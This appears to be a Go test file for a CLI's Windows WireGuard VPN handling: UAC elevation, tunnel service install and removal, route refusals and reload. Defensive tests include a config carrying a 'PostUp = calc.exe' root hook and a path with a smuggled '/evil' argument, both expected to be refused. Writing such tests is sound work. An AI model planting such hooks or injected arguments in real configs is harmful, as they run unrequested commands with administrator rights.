	want := vpnTestWGExe + ` /installtunnelservice "` + e.vpnFile() + `"`
	if len(w.runAs) != 1 || w.runAs[0] != want {
		t.Fatalf("runas %q, want %q", w.runAs, want)
	}
	if w.logged() != "" {
		t.Errorf("ran directly too: %q", w.logged())
	}
	if !strings.Contains(out.String(), "The VPN is up (isard-vpn).") || !strings.Contains(errb.String(), "administrator rights") {
		t.Errorf("out %s err %s", out, errb)
	}
	vpnNoSecret(t, out, errb)

	out.Reset()
	if err := VPN(e, []string{"status", "--json"}); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(out.String(), `"by": "wireguard"`) || !strings.Contains(out.String(), `"up": true`) {
		t.Errorf("status: %s", out)
	}
	if used, _ := e.vpnConfInUse(); !used {
		t.Error("the tunnel service reads the file at every start: forget must keep it")
	}

	if err := VPN(e, []string{"down"}); err != nil {
		t.Fatal(err)
	}
	if want := vpnTestWGExe + ` /uninstalltunnelservice "isard-vpn"`; len(w.runAs) != 2 || w.runAs[1] != want {
		t.Fatalf("down: %q, want %q", w.runAs, want)
	}
}

func TestVPNWindowsElevatedRunsDirectly(t *testing.T) {
	w := &vpnWorld{adapters: vpnWinLAN(), elevated: true}
	e, _, _ := vpnEnv(t, w, "windows", map[string]string{"ProgramW6432": `C:\Program Files`, "ProgramFiles": `C:\Program Files (x86)`})
	vpnSave(t, e, vpnTestConf)
	if err := VPN(e, []string{"up"}); err != nil {
		t.Fatal(err)
	}
	if got, want := w.logged(), vpnTestWGExe+" /installtunnelservice "+e.vpnFile(); got != want || len(w.runAs) != 0 {
		t.Fatalf("log %q, want %q (runas %v)", got, want, w.runAs)
	}
	w.root = nil
	if err := VPN(e, []string{"down"}); err != nil || w.logged() != vpnTestWGExe+" /uninstalltunnelservice isard-vpn" {
		t.Fatalf("down: %v %q", err, w.logged())
	}
}

func TestVPNWindowsRefusals(t *testing.T) {
	// wireguard.exe missing: said before anything is downloaded.
	w := &vpnWorld{adapters: vpnWinLAN(), missing: map[string]bool{"wireguard.exe": true}}
	e, _, _ := vpnEnv(t, w, "windows", nil)
	if err := VPN(e, []string{"up"}); err == nil || !strings.Contains(err.Error(), "WireGuard for Windows not found") || len(w.requests) != 0 {
		t.Fatalf("no wireguard.exe: %v %v", err, w.requests)
	}

	// UAC prompt dismissed.
	w = &vpnWorld{adapters: vpnWinLAN(), runAsErr: wgwin.ErrCancelled}
	e, _, _ = vpnEnv(t, w, "windows", nil)
	vpnSave(t, e, vpnTestConf)
	if err := VPN(e, []string{"up"}); err == nil || !strings.Contains(err.Error(), "prompt was dismissed") {
		t.Fatalf("dismissed: %v", err)
	}

	// The config outside the user's profile: never handed to SYSTEM.
	w = &vpnWorld{adapters: vpnWinLAN()}
	e, _, _ = vpnEnv(t, w, "windows", nil)
	e.Dir = t.TempDir()
	vpnSave(t, e, vpnTestConf)
	if err := VPN(e, []string{"up"}); err == nil || !strings.Contains(err.Error(), "user profile") || len(w.runAs) != 0 {
		t.Fatalf("outside the profile: %v %v", err, w.runAs)
	}

	// A root hook in the saved file: refused before the prompt.
	w = &vpnWorld{adapters: vpnWinLAN()}
	e, _, _ = vpnEnv(t, w, "windows", nil)
	vpnSave(t, e, vpnTestConf+"\nPostUp = calc.exe")
	if err := VPN(e, []string{"up"}); err == nil || !strings.Contains(err.Error(), "Refusing") || len(w.runAs) != 0 {
		t.Fatalf("hook: %v %v", err, w.runAs)
	}

	// Can't read the adapters: the routes can't be checked, so the config is refused.
	w = &vpnWorld{adErr: errors.New("boom")}
	e, _, _ = vpnEnv(t, w, "windows", nil)
	if err := VPNConfig(e, nil); err == nil || !strings.Contains(err.Error(), "networks") {
		t.Fatalf("no adapters: %v", err)
	}

	// A route over the LAN or the DNS server (from the adapters) is refused; the tunnel's
	// own adapter isn't a local network.
	for _, r := range []string{"192.168.99.0/24", "10.1.0.0/16"} {
		w = &vpnWorld{adapters: vpnWinLAN(), server: strings.Replace(vpnTestConf, "10.2.0.0/16", r, 1)}
		e, _, _ = vpnEnv(t, w, "windows", nil)
		if err := VPNConfig(e, nil); err == nil || !strings.Contains(err.Error(), "Refusing") {
			t.Errorf("route %s: %v", r, err)
		}
	}

	// The tunnel service never starts.
	w = &vpnWorld{adapters: vpnWinLAN(), never: true}
	e, _, _ = vpnEnv(t, w, "windows", nil)
	vpnSave(t, e, vpnTestConf)
	if err := VPN(e, []string{"up"}); err == nil || !strings.Contains(err.Error(), "didn't start within 30 s") || !strings.Contains(err.Error(), "vpn down") {
		t.Fatalf("never starts: %v", err)
	}
}

// The WireGuard app runs a tunnel of the same name from its own copy: not ours to stop.
func TestVPNWindowsAppTunnel(t *testing.T) {
	w := &vpnWorld{adapters: vpnWinLAN(), svc: wgwin.Service{Installed: true, Running: true,
		Command: `"` + vpnTestWGExe + `" /tunnelservice "C:\Program Files\WireGuard\Data\Configurations\isard-vpn.conf.dpapi"`}}
	e, out, _ := vpnEnv(t, w, "windows", nil)
	vpnSave(t, e, vpnTestConf)
	if err := VPN(e, []string{"down"}); err == nil || !strings.Contains(err.Error(), "another tool") || len(w.runAs) != 0 {
		t.Fatalf("down: %v %v", err, w.runAs)
	}
	if err := VPNReload(e, nil); err == nil || !strings.Contains(err.Error(), "WireGuard app") || len(w.requests) != 0 {
		t.Fatalf("reload: %v %v", err, w.requests)
	}
	if used, _ := e.vpnConfInUse(); used {
		t.Error("the app's tunnel doesn't use our file")
	}
	w.svc.Running = false
	if err := VPN(e, []string{"up"}); err == nil || !strings.Contains(err.Error(), "WireGuard app") || len(w.runAs) != 0 {
		t.Fatalf("up over the app's stopped tunnel: %v %v", err, w.runAs)
	}
	VPN(e, []string{"status"})
	if !strings.HasPrefix(out.String(), "VPN: down\n") {
		t.Errorf("status: %q", out)
	}
}

func TestVPNWindowsReloadAndApply(t *testing.T) {
	w := &vpnWorld{adapters: vpnWinLAN(), elevated: true}
	e, _, _ := vpnEnv(t, w, "windows", nil)
	vpnSave(t, e, vpnTestConf)
	w.svcAfter("/installtunnelservice")
	w.server = vpnTestChanged
	if err := VPNConfig(e, []string{"--apply"}); err != nil {
		t.Fatal(err)
	}
	f := e.vpnFile()
	if got, want := w.logged(), vpnTestWGExe+" /uninstalltunnelservice isard-vpn;"+vpnTestWGExe+" /installtunnelservice "+f; got != want {
		t.Fatalf("--apply: %q, want %q", got, want)
	}
	w.root = nil
	if err := VPNReload(e, nil); err != nil {
		t.Fatal(err)
	}
	if w.count("PUT /api/v4/item/user/reset-vpn") != 1 || w.logged() != vpnTestWGExe+" /uninstalltunnelservice isard-vpn;"+vpnTestWGExe+" /installtunnelservice "+f {
		t.Fatalf("reload: %q %v", w.logged(), w.requests)
	}
}

// Uninstalling returns while the service is still stopping: installing again waits for it.
func TestVPNWindowsReinstallWaitsForTheOldService(t *testing.T) {
	w := &vpnWorld{adapters: vpnWinLAN(), elevated: true, pending: 3}
	e, _, _ := vpnEnv(t, w, "windows", nil)
	vpnSave(t, e, vpnTestConf)
	w.svcAfter("/installtunnelservice")
	w.server = vpnTestChanged
	if err := VPNConfig(e, []string{"--apply"}); err != nil {
		t.Fatalf("--apply over a service still stopping: %v (log %q)", err, w.logged())
	}
	if w.pending != 0 {
		t.Errorf("installed again before the old service was gone (%d polls left)", w.pending)
	}
}

// Installed but not running (failed to start, or stopped in services.msc): it would start with
// Windows, so down removes it, and then the config is no longer in use.
func TestVPNWindowsDownRemovesAStoppedService(t *testing.T) {
	w := &vpnWorld{adapters: vpnWinLAN(), elevated: true}
	e, out, _ := vpnEnv(t, w, "windows", nil)
	vpnSave(t, e, vpnTestConf)
	w.svcAfter("/installtunnelservice")
	w.svc.Running, w.svc.Stopped = false, true
	if used, _ := e.vpnConfInUse(); !used {
		t.Fatal("a stopped service still reads the file at the next start")
	}
	if err := VPN(e, []string{"down"}); err != nil || w.logged() != vpnTestWGExe+" /uninstalltunnelservice isard-vpn" {
		t.Fatalf("down: %v %q", err, w.logged())
	}
	if !strings.Contains(out.String(), "removed its stopped tunnel service") {
		t.Errorf("out: %s", out)
	}
	if used, _ := e.vpnConfInUse(); used {
		t.Error("after down the file may go")
	}
}

func TestVPNWinQuote(t *testing.T) {
	if q, err := vpnWinQuote(`C:\Users\Anna Puig\AppData\Roaming\isardvdi-cli\isard-vpn.conf`); err != nil || q != `"C:\Users\Anna Puig\AppData\Roaming\isardvdi-cli\isard-vpn.conf"` {
		t.Errorf("%q %v", q, err)
	}
	for _, s := range []string{`C:\a" /evil "`, "C:\\a\nb", `C:\dir\`} {
		if _, err := vpnWinQuote(s); err == nil {
			t.Errorf("%q quoted", s)
		}
	}
}

func TestVPNRegistered(t *testing.T) {
	for _, n := range []string{"vpn", "vpn-config", "vpn-reload", "vpn-restart"} {
		if Registry[n] == nil {
			t.Errorf("%s not registered", n)
		}
	}
	if s, _ := Lookup("vpn"); s.NoHooks {
		t.Error("vpn must keep the hooks (key renewal); they skip 'vpn status' themselves")
	}
}

// The service is "start pending" while WireGuard reads the config; one that then stops on its own
// is a failure, said at once, never "The VPN is up".
func TestVPNWindowsUpServiceThatDies(t *testing.T) {
	w := &vpnWorld{adapters: vpnWinLAN(), elevated: true, dies: true}
	e, out, _ := vpnEnv(t, w, "windows", nil)
	err := VPN(e, []string{"up"})
	if err == nil || !strings.Contains(err.Error(), "started and stopped (code 1)") || strings.Contains(out.String(), "The VPN is up") {
		t.Fatalf("%v / %s", err, out)
	}
}
